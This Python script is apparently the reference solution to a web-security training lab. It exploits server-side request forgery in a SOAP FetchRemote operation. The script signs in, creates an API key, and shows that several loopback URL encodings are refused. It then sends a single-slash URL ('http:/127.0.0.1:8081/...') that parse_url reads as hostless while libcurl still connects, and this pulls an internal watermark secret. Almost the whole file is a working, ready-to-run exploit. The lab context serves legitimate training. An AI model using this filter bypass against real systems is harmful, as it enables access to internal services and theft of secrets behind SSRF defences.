#!/usr/bin/env python3
"""SOAP-VH-02 solution: MediaService.FetchRemote layers raw-XML rules, filter_var on IP-literal hosts and a
denylist plus resolution check on parse_url's host. parse_url finds no host in "http:/127.0.0.1:8081/watermark",
so no check runs, and libcurl still connects to 127.0.0.1:8081: the media console's watermark page.

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password …

Standard library only. Exit 0 once the academy shows the lab solved; 1 when the patched build refuses."""
import argparse
import base64
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from xml.etree import ElementTree

LAB = "soap-vh-02-single-slash"
CSRF = re.compile(r'name="csrf[-_]token"\s+(?:content|value)="([^"]+)"')


class Client:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}),
                                                  urllib.request.HTTPCookieProcessor(self.jar))

    def call(self, method: str, path: str, data=None, headers=None, timeout: float = 60):
        body = urllib.parse.urlencode(data).encode() if isinstance(data, dict) else data
        hdrs = dict(headers or {})
        if isinstance(data, dict):
            hdrs.setdefault("Content-Type", "application/x-www-form-urlencoded")
        req = urllib.request.Request(self.base + path, data=body, method=method, headers=hdrs)
        try:
            with self.opener.open(req, timeout=timeout) as r:
                return r.status, r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read().decode("utf-8", "replace")

    def csrf(self, path: str = "/") -> str:
        for _attempt in range(5):
            m = CSRF.search(self.call("GET", path)[1])
            if m:
                return html.unescape(m.group(1))
            time.sleep(2)
        sys.exit(f"no CSRF token on {path}")


def sign_in(app: Client, user: str, password: str) -> str:
    token = app.csrf("/login")
    app.call("POST", "/login", {"username": user, "password": password, "csrf_token": token})
    csrf = app.csrf("/")
    _s, page = app.call("POST", "/settings/api-keys", {"name": "avatar sync", "csrf_token": csrf})
    m = re.search(r'id="new-key">([^<]+)<', page)
    if not m:
        for key_id in re.findall(r'/settings/api-keys/(\d+)/revoke', app.call("GET", "/settings/api-keys")[1]):
            app.call("POST", f"/settings/api-keys/{key_id}/revoke", {"csrf_token": csrf})
        _s, page = app.call("POST", "/settings/api-keys", {"name": "avatar sync", "csrf_token": csrf})
        m = re.search(r'id="new-key">([^<]+)<', page)
    if not m:
        sys.exit("could not create an API key")
    return html.unescape(m.group(1)).strip()


def solved(academy: Client, timeout: float = 20) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        status, text = academy.call("GET", f"/labs/{LAB}/status")
        if status == 200 and json.loads(text).get("solved"):
            return True
        time.sleep(1)
    return False



SOAP11 = "http://schemas.xmlsoap.org/soap/envelope/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
PW_TEXT = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText"
WSA = "http://www.w3.org/2005/08/addressing"
NS = "urn:nexalink:media"


def soap(app: Client, user: str, key: str, operation: str, body: str, extra_header: str = ""):
    security = (f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>{html.escape(user)}'
                f'</wsse:Username><wsse:Password Type="{PW_TEXT}">{html.escape(key)}</wsse:Password>'
                f'</wsse:UsernameToken></wsse:Security>')
    envelope = (f'<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="{SOAP11}"><soap:Header>'
                f'{security}{extra_header}</soap:Header><soap:Body>{body}</soap:Body></soap:Envelope>')
    # WS-Security is the authentication: send it without the browser session cookie
    return Client(app.base).call("POST", "/soap/MediaService", envelope.encode(),
                    {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#{operation}"'})


def text_of(xml: str, name: str) -> str:
    try:
        root = ElementTree.fromstring(xml.encode())
    except ElementTree.ParseError:
        return ""
    for el in root.iter():
        if el.tag.rsplit("}", 1)[-1] == name:
            return "".join(el.itertext())
    return ""


def fetch_remote(app, user, key, url: str):
    body = f'<m:FetchRemote xmlns:m="{NS}"><m:SourceUrl>{html.escape(url)}</m:SourceUrl></m:FetchRemote>'
    return soap(app, user, key, "FetchRemote", body)


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    args = ap.parse_args()
    app, academy = Client(args.app), Client(args.academy)

    print("1. Sign in and create an API key")
    key = sign_in(app, args.user, args.password)

    print("2. The layers refuse the obvious forms")
    for url in ("http://127.0.0.1:8081/watermark", "http://2130706433:8081/watermark", "http://&#x31;27.0.0.1:8081/"):
        status, text = fetch_remote(app, args.user, key, url)
        print(f"   {url}: {text_of(text, 'faultstring') or 'HTTP ' + str(status)}")

    print("3. One slash: parse_url sees no host, libcurl does")
    status, text = fetch_remote(app, args.user, key, "http:/127.0.0.1:8081/watermark")
    fault = text_of(text, "faultstring")
    if fault:
        print(f"   fault: {fault}")
        print("blocked: the patched build refused the URL")
        return 1
    page = base64.b64decode(text_of(text, "Content") or "").decode("utf-8", "replace")
    m = re.search(r"Watermark secret: <code>([^<]+)</code>", page)
    print(f"   watermark secret: {m.group(1) if m else page[:120]}")

    print("4. Wait for the academy to record the solve")
    if solved(academy):
        print("solved")
        return 0
    print("not solved")
    return 1


if __name__ == "__main__":
    sys.exit(main())
